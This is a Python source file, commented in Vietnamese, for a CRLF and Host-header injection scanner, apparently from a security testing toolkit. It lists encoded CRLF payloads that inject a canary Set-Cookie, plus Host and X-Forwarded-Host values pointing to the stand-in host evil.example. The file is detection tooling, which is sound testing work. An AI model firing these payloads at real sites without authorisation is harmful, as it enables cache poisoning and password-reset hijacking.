#!/usr/bin/env python3
"""Scanner chèn CRLF/HTTP response splitting và Host header.

Thử chuỗi xuống dòng cùng biến thể mã hóa trong path/query, Host hoặc forwarding header, rồi tìm Set-Cookie chứa dấu canary trong header phản hồi. Dấu riêng giúp đối chiếu request với header được tạo; cần đọc ngữ cảnh để xác nhận tác động.

Phần tạo payload và phân loại không gửi mạng, có unit test; scan() mới gửi request. CRLF có thể dẫn tới chèn cookie, đầu độc cache, chèn body hoặc Location; Host header sai có thể làm lệch URL reset mật khẩu hoặc cache. Các hậu quả này cần chứng minh riêng.

Cách dùng:
  tools/crlf_scanner.py 'https://target.com/redirect?url=x'
  tools/crlf_scanner.py -l urls.txt --json
  tools/crlf_scanner.py https://target.com/ --host-header
"""
from __future__ import annotations

import argparse
import json
import os
import sys
import urllib.error
import urllib.request
from dataclasses import dataclass
from pathlib import Path
from urllib.parse import urlparse, urlunparse

_REPO = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
if _REPO not in sys.path:
    sys.path.insert(0, _REPO)
from tools.safe_http import safe_urlopen  # noqa: E402

USER_AGENT = "poirot/crlf_scanner"
CANARY = "crlftest"
CANARY_HEADER = "Set-Cookie"


def crlf_payloads(canary: str = CANARY) -> list[str]:
    """Các payload CRLF cho path/query, mỗi biến thể thử chèn Set-Cookie. Bao gồm ký tự thô, mã hóa một/hai lần, riêng LF/CR và các biến thể Unicode/chuẩn hóa %E5%98%8A, %E5%98%8D được nguồn dùng để thử bộ lọc xuống dòng đơn giản."""
    marker = f"{CANARY_HEADER}:{canary}=1"
    seqs = [
        f"%0d%0a{marker}",          # CRLF đã mã hóa.
        f"%0a{marker}",             # Chỉ dùng LF.
        f"%0d{marker}",             # Chỉ dùng CR.
        f"%23%0d%0a{marker}",       # Fragment rồi tới CRLF.
        f"%250d%250a{marker}",      # CRLF mã hóa hai lần.
        f"%E5%98%8A%E5%98%8D{marker}",  # Biến thể Unicode mà nguồn gọi là UTF-8 overlong để thử cách chuẩn hóa CR/LF.
        f"\r\n{marker}",            # Ký tự thô; một số thư viện có thể chuyển nguyên dạng.
        f"%0d%0a%20{marker}",       # CRLF kèm khoảng trắng đầu để thử header folding.
        f"%u000d%u000a{marker}",    # Escape Unicode kiểu IIS.
    ]
    return seqs


def detect_injection(resp_headers: dict[str, str], canary: str = CANARY) -> str | None:
    """Trả giá trị header khớp nếu canary đã xuất hiện như header được chèn. resp_headers là mapping header được so tên gần như không phân biệt hoa/thường."""
    want = f"{canary}=1"
    for k, v in resp_headers.items():
        if k.lower() == CANARY_HEADER.lower() and want in (v or "").replace(" ", ""):
            return v
    return None


def host_header_payloads(target_host: str, attacker: str = "evil.example") -> list[dict[str, str]]:
    """Các bộ Host/forwarding header để thử ảnh hưởng đến liên kết reset."""
    return [
        {"Host": attacker},
        {"Host": target_host, "X-Forwarded-Host": attacker},
        {"Host": target_host, "X-Forwarded-Host": attacker, "X-Forwarded-Scheme": "http"},
        {"Host": f"{target_host}\n{CANARY_HEADER}:{CANARY}=1"},  # CRLF nằm trong Host.
        {"Host": target_host, "X-Host": attacker},
        {"Host": target_host, "Forwarded": f"host={attacker}"},
    ]


@dataclass
class CrlfFinding:
    url: str
    vector: str          # Loại phép thử: query hoặc host-header.
    payload: str
    evidence: str
    severity: str = "HIGH"

    def as_dict(self) -> dict:
        return {
            "url": self.url, "vector": self.vector, "payload": self.payload,
            "evidence": self.evidence, "severity": self.severity,
        }


def _inject_into_path(url: str, payload: str) -> str:
    """Nối payload CRLF vào phần path."""
    p = urlparse(url)
    new_path = (p.path or "/").rstrip("/") + "/" + payload
    return urlunparse((p.scheme, p.netloc, new_path, p.params, p.query, ""))


def _send(url: str, extra_headers: dict[str, str] | None, timeout: int) -> dict[str, str]:
    headers = {"User-Agent": USER_AGENT}
    if extra_headers:
        headers.update(extra_headers)
    req = urllib.request.Request(url, headers=headers, method="GET")
    try:
        with safe_urlopen(req, timeout=timeout) as resp:
            return dict(resp.headers.items())
    except urllib.error.HTTPError as e:
        return dict(e.headers.items()) if e.headers else {}
    except (urllib.error.URLError, TimeoutError, ConnectionError, ValueError):
        # ValueError: urllib từ chối CR/LF thô trong URL; đó là lớp bảo vệ của thư viện,
        # còn các dạng đã mã hóa vẫn có thể được gửi.
        return {}


def scan(url: str, host_header: bool = False, timeout: int = 15) -> list[CrlfFinding]:
    findings: list[CrlfFinding] = []
    for payload in crlf_payloads():
        target = _inject_into_path(url, payload)
        hdrs = _send(target, None, timeout)
        ev = detect_injection(hdrs)
        if ev:
            findings.append(CrlfFinding(target, "query", payload, ev))
    if host_header:
        host = urlparse(url).hostname or ""
        for hset in host_header_payloads(host):
            hdrs = _send(url, hset, timeout)
            ev = detect_injection(hdrs)
            # Cũng ghi tín hiệu khi host do bên thử chọn xuất hiện trong Location; cần xác minh tác động reset riêng.
            loc = next((v for k, v in hdrs.items() if k.lower() == "location"), "")
            if ev:
                findings.append(CrlfFinding(url, "host-header", json.dumps(hset), ev))
            elif "evil.example" in loc:
                findings.append(CrlfFinding(
                    url, "host-header", json.dumps(hset),
                    f"attacker host reflected in Location: {loc}", "MEDIUM",
                ))
    return findings


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(description="CRLF / header-injection scanner")
    ap.add_argument("url", nargs="?")
    ap.add_argument("-l", "--list", help="file of URLs")
    ap.add_argument("--host-header", action="store_true",
                    help="also test Host / X-Forwarded-Host injection")
    ap.add_argument("--timeout", type=int, default=15)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args(argv)

    urls: list[str] = []
    if args.list:
        urls += [l.strip() for l in Path(args.list).read_text().splitlines() if l.strip()]
    if args.url:
        urls.append(args.url)
    if not urls:
        ap.error("provide a URL or -l <file>")

    out: list[CrlfFinding] = []
    for u in urls:
        fs = scan(u, host_header=args.host_header, timeout=args.timeout)
        out += fs
        if not args.json:
            if fs:
                for f in fs:
                    print(f"[{f.severity}] CRLF via {f.vector}: {f.url}")
                    print(f"    payload:  {f.payload}")
                    print(f"    evidence: {f.evidence}")
            else:
                print(f"[ok] {u} — no CRLF injection detected")

    if args.json:
        print(json.dumps([f.as_dict() for f in out], indent=2))
    return 2 if out else 0


if __name__ == "__main__":
    sys.exit(main())
